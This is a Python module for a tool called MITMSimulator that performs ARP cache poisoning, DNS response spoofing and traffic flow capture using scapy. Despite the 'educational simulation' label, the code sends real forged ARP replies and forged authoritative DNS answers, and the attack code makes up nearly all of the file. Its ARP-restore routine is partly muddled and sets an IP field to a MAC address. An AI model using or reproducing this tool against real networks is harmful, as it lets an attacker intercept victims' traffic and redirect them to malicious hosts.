"""
NetworkSentinel - ARP/DNS Flow Analyzer (MitM Simulator)
Educational Man-in-the-Middle simulation for traffic flow analysis
"""

import threading
import time
import socket
import struct
from typing import Dict, List, Optional, Callable
from dataclasses import dataclass, field
from datetime import datetime
from collections import defaultdict

from scapy.all import (
    ARP, Ether, IP, UDP, TCP, DNS, DNSQR, DNSRR,
    send, sendp, sniff, sr1, getmacbyip, conf
)

from ..core.logger import get_logger


@dataclass
class CapturedFlow:
    """Represents a captured network flow"""
    src_ip: str
    dst_ip: str
    src_port: int
    dst_port: int
    protocol: str
    packet_count: int = 0
    byte_count: int = 0
    first_seen: datetime = field(default_factory=datetime.now)
    last_seen: datetime = field(default_factory=datetime.now)
    dns_queries: List[str] = field(default_factory=list)


@dataclass
class ARPEntry:
    """ARP cache entry"""
    ip: str
    mac: str
    is_spoofed: bool = False
    original_mac: Optional[str] = None


class MITMSimulator:
    """
    ARP/DNS Flow Analyzer - Educational MitM Simulation
    Demonstrates how ARP spoofing and DNS spoofing work for educational purposes
    
    WARNING: Use only on networks you own or have explicit permission to test
    """
    
    def __init__(self, interface: Optional[str] = None):
        """
        Initialize MitM simulator
        
        Args:
            interface: Network interface to use
        """
        self.interface = interface
        self.logger = get_logger()
        self.is_active: bool = False
        self._stop_event = threading.Event()
        self._spoof_thread: Optional[threading.Thread] = None
        self._sniff_thread: Optional[threading.Thread] = None
        self._callbacks: List[Callable] = []
        
        # ARP spoofing state
        self.arp_cache: Dict[str, ARPEntry] = {}
        self.spoof_targets: List[str] = []
        self.gateway_ip: Optional[str] = None
        
        # DNS spoofing state
        self.dns_spoof_map: Dict[str, str] = {}  # domain -> spoofed IP
        self.dns_queries_captured: List[Dict] = []
        
        # Traffic analysis
        self.flows: Dict[str, CapturedFlow] = {}
        self.packets_captured: int = 0
        self.bytes_captured: int = 0
        
        # Statistics
        self.start_time: Optional[datetime] = None
        
        # Initialize interface
        self._init_interface()
    
    def _init_interface(self):
        """Initialize network interface"""
        try:
            if self.interface:
                conf.iface = self.interface
            else:
                self.interface = conf.iface
            
            self.local_ip = socket.gethostbyname(socket.gethostname())
            parts = self.local_ip.rsplit('.', 1)
            self.gateway_ip = f"{parts[0]}.1"
            
        except Exception as e:
            self.logger.error(f"Failed to initialize interface: {e}")
    
    def start_arp_spoof(self, target_ip: str, gateway_ip: Optional[str] = None,
                       bidirectional: bool = True) -> bool:
        """
        Start ARP spoofing simulation
        
        Args:
            target_ip: Target IP to spoof
            gateway_ip: Gateway IP (default: auto-detected)
            bidirectional: Spoof both target and gateway
            
        Returns:
            True if started successfully
        """
        if self.is_active:
            return False
        
        self.is_active = True
        self._stop_event.clear()
        self.start_time = datetime.now()
        
        if gateway_ip:
            self.gateway_ip = gateway_ip
        
        self.spoof_targets = [target_ip]
        
        # Store original ARP entries
        self._store_original_arp(target_ip)
        if bidirectional:
            self._store_original_arp(self.gateway_ip)
        
        self._spoof_thread = threading.Thread(
            target=self._arp_spoof_loop,
            args=(target_ip, bidirectional)
        )
        self._spoof_thread.start()
        
        self.logger.info(f"Started ARP spoof simulation: {target_ip} <-> {self.gateway_ip}")
        return True
    
    def _store_original_arp(self, ip: str):
        """Store original ARP entry for restoration"""
        try:
            mac = getmacbyip(ip)
            if mac:
                self.arp_cache[ip] = ARPEntry(
                    ip=ip,
                    mac=mac,
                    is_spoofed=False,
                    original_mac=mac
                )
        except Exception as e:
            self.logger.debug(f"Error storing ARP for {ip}: {e}")
    
    def _arp_spoof_loop(self, target_ip: str, bidirectional: bool):
        """ARP spoofing loop"""
        try:
            while not self._stop_event.is_set():
                # Tell target we are the gateway
                self._send_arp_reply(target_ip, self.gateway_ip)
                
                # Tell gateway we are the target
                if bidirectional:
                    self._send_arp_reply(self.gateway_ip, target_ip)
                
                time.sleep(1.5)
            
            # Restore ARP caches on exit
            self.stop_arp_spoof(restore=True)
            
        except Exception as e:
            self.logger.error(f"ARP spoof error: {e}")
        finally:
            self.is_active = False
    
    def _send_arp_reply(self, target_ip: str, victim_ip: str):
        """Send ARP reply (spoof)"""
        try:
            # Get victim's real MAC
            victim_mac = getmacbyip(victim_ip) or "ff:ff:ff:ff:ff:ff"
            
            arp = ARP(
                op=2,  # Reply
                psrc=victim_ip,
                pdst=target_ip,
                hwdst=victim_mac,
                hwsrc=self._get_interface_mac()
            )
            send(arp, verbose=False, count=1)
            
            # Track spoofed entry
            if target_ip not in self.arp_cache:
                self.arp_cache[target_ip] = ARPEntry(
                    ip=target_ip,
                    mac=self._get_interface_mac(),
                    is_spoofed=True,
                    original_mac=victim_mac
                )
            
        except Exception as e:
            self.logger.debug(f"Error sending ARP reply: {e}")
    
    def _get_interface_mac(self) -> str:
        """Get interface MAC address"""
        try:
            from scapy.all import get_if_hwaddr
            return get_if_hwaddr(self.interface)
        except Exception:
            return "00:11:22:33:44:55"
    
    def stop_arp_spoof(self, restore: bool = True):
        """
        Stop ARP spoofing
        
        Args:
            restore: Restore original ARP entries
        """
        self._stop_event.set()
        
        if restore:
            # Send correct ARP entries to restore
            for ip, entry in self.arp_cache.items():
                if entry.is_spoofed and entry.original_mac:
                    arp = ARP(
                        op=2,
                        psrc=entry.original_mac,  # Actually IP
                        pdst=ip,
                        hwdst=entry.original_mac,
                        hwsrc=entry.original_mac
                    )
                    # Fix: send proper ARP correction
                    arp_correct = ARP(
                        op=2,
                        psrc=self.gateway_ip if ip != self.gateway_ip else self.spoof_targets[0],
                        pdst=ip,
                        hwdst=entry.original_mac
                    )
                    send(arp_correct, verbose=False, count=3)
            
            self.logger.info("Restored ARP caches")
        
        self.is_active = False
        if self._spoof_thread:
            self._spoof_thread.join(timeout=5)
        self.logger.info("Stopped ARP spoof simulation")
    
    def start_dns_spoof(self, domain_map: Dict[str, str],
                       target_ip: Optional[str] = None) -> bool:
        """
        Start DNS spoofing simulation
        
        Args:
            domain_map: Map of domains to spoofed IPs
            target_ip: Specific target (None = all)
            
        Returns:
            True if started
        """
        if self.is_active:
            return False
        
        self.is_active = True
        self._stop_event.clear()
        self.start_time = datetime.now()
        self.dns_spoof_map = domain_map
        self._dns_target = target_ip
        
        self._sniff_thread = threading.Thread(
            target=self._dns_spoof_loop,
            args=(target_ip,)
        )
        self._sniff_thread.start()
        
        self.logger.info(f"Started DNS spoof simulation: {domain_map}")
        return True
    
    def _dns_spoof_loop(self, target_ip: Optional[str]):
        """DNS spoofing sniffing loop"""
        try:
            def packet_handler(pkt):
                if pkt.haslayer(DNS) and pkt.haslayer(DNSQR):
                    query = pkt[DNSQR].qname.decode()
                    
                    # Check if we should spoof this query
                    for domain, spoof_ip in self.dns_spoof_map.items():
                        if domain in query:
                            # Send spoofed DNS response
                            self._send_dns_spoof(pkt, spoof_ip)
                            
                            # Log the query
                            self.dns_queries_captured.append({
                                'domain': query,
                                'spoofed_to': spoof_ip,
                                'source': pkt[IP].src,
                                'timestamp': datetime.now().isoformat()
                            })
                            
                            self._notify_callbacks('dns_spoofed', {
                                'domain': query,
                                'spoofed_to': spoof_ip
                            })
                            break
            
            # Build filter
            dns_filter = "udp port 53"
            if target_ip:
                dns_filter += f" and host {target_ip}"
            
            sniff(
                iface=self.interface,
                filter=dns_filter,
                prn=packet_handler,
                store=0,
                stop_filter=lambda x: self._stop_event.is_set()
            )
            
        except Exception as e:
            self.logger.error(f"DNS spoof error: {e}")
        finally:
            self.is_active = False
    
    def _send_dns_spoof(self, original_pkt, spoof_ip: str):
        """Send spoofed DNS response"""
        try:
            query = original_pkt[DNSQR].qname
            
            dns_response = IP(
                dst=original_pkt[IP].src,
                src=original_pkt[IP].dst
            )/UDP(
                dport=original_pkt[UDP].sport,
                sport=53
            )/DNS(
                id=original_pkt[DNS].id,
                qr=1,  # Response
                aa=1,  # Authoritative
                qd=original_pkt[DNS].qd,
                ans=DNSRR(
                    rrname=query,
                    rdata=spoof_ip,
                    ttl=60
                )
            )
            
            send(dns_response, verbose=False)
            
        except Exception as e:
            self.logger.debug(f"Error sending DNS spoof: {e}")
    
    def stop_dns_spoof(self):
        """Stop DNS spoofing"""
        self._stop_event.set()
        self.is_active = False
        if self._sniff_thread:
            self._sniff_thread.join(timeout=5)
        self.logger.info("Stopped DNS spoof simulation")
    
    def start_traffic_capture(self, duration: int = 60,
                            filter_str: str = "") -> bool:
        """
        Start capturing traffic for analysis
        
        Args:
            duration: Capture duration
            filter_str: BPF filter string
            
        Returns:
            True if started
        """
        if self.is_active:
            return False
        
        self.is_active = True
        self._stop_event.clear()
        self.start_time = datetime.now()
        
        self._sniff_thread = threading.Thread(
            target=self._traffic_capture_loop,
            args=(duration, filter_str)
        )
        self._sniff_thread.start()
        
        self.logger.info("Started traffic capture")
        return True
    
    def _traffic_capture_loop(self, duration: int, filter_str: str):
        """Traffic capture loop"""
        try:
            start_time = time.time()
            
            def packet_handler(pkt):
                self.packets_captured += 1
                self.bytes_captured += len(pkt)
                
                if pkt.haslayer(IP):
                    self._analyze_flow(pkt)
            
            sniff(
                iface=self.interface,
                filter=filter_str,
                prn=packet_handler,
                store=0,
                stop_filter=lambda x: (
                    self._stop_event.is_set() or 
                    (duration > 0 and (time.time() - start_time) > duration)
                )
            )
            
        except Exception as e:
            self.logger.error(f"Traffic capture error: {e}")
        finally:
            self.is_active = False
    
    def _analyze_flow(self, pkt):
        """Analyze packet and update flow tracking"""
        try:
            src_ip = pkt[IP].src
            dst_ip = pkt[IP].dst
            protocol = pkt[IP].proto
            
            src_port = 0
            dst_port = 0
            
            if pkt.haslayer(TCP):
                src_port = pkt[TCP].sport
                dst_port = pkt[TCP].dport
                proto_str = "TCP"
            elif pkt.haslayer(UDP):
                src_port = pkt[UDP].sport
                dst_port = pkt[UDP].dport
                proto_str = "UDP"
            else:
                proto_str = f"IP_{protocol}"
            
            # Create flow key
            flow_key = f"{src_ip}:{src_port}->{dst_ip}:{dst_port}_{proto_str}"
            
            if flow_key not in self.flows:
                self.flows[flow_key] = CapturedFlow(
                    src_ip=src_ip,
                    dst_ip=dst_ip,
                    src_port=src_port,
                    dst_port=dst_port,
                    protocol=proto_str
                )
            
            flow = self.flows[flow_key]
            flow.packet_count += 1
            flow.byte_count += len(pkt)
            flow.last_seen = datetime.now()
            
            # Track DNS queries
            if pkt.haslayer(DNS) and pkt.haslayer(DNSQR):
                query = pkt[DNSQR].qname.decode()
                flow.dns_queries.append(query)
                
        except Exception:
            pass
    
    def stop_traffic_capture(self):
        """Stop traffic capture"""
        self._stop_event.set()
        self.is_active = False
        if self._sniff_thread:
            self._sniff_thread.join(timeout=5)
        self.logger.info("Stopped traffic capture")
    
    def add_callback(self, callback: Callable):
        """Add callback for events"""
        self._callbacks.append(callback)
    
    def remove_callback(self, callback: Callable):
        """Remove callback"""
        if callback in self._callbacks:
            self._callbacks.remove(callback)
    
    def _notify_callbacks(self, event: str, data: dict):
        """Notify callbacks"""
        for callback in self._callbacks:
            try:
                callback(event, data)
            except Exception as e:
                self.logger.error(f"Callback error: {e}")
    
    def get_statistics(self) -> dict:
        """Get simulation statistics"""
        return {
            "is_active": self.is_active,
            "packets_captured": self.packets_captured,
            "bytes_captured": self.bytes_captured,
            "active_flows": len(self.flows),
            "dns_queries_captured": len(self.dns_queries_captured),
            "arp_entries": len(self.arp_cache),
            "spoofed_entries": len([e for e in self.arp_cache.values() if e.is_spoofed]),
            "duration": (datetime.now() - self.start_time).total_seconds() 
                       if self.start_time else 0,
        }
    
    def get_flows(self) -> List[Dict]:
        """Get captured flows"""
        return [
            {
                'key': key,
                'src_ip': flow.src_ip,
                'dst_ip': flow.dst_ip,
                'src_port': flow.src_port,
                'dst_port': flow.dst_port,
                'protocol': flow.protocol,
                'packet_count': flow.packet_count,
                'byte_count': flow.byte_count,
                'dns_queries': flow.dns_queries,
            }
            for key, flow in self.flows.items()
        ]
    
    def export_results(self, format: str = 'json') -> str:
        """Export simulation results"""
        import json
        
        return json.dumps({
            "statistics": self.get_statistics(),
            "flows": self.get_flows(),
            "dns_queries": self.dns_queries_captured,
        }, indent=2)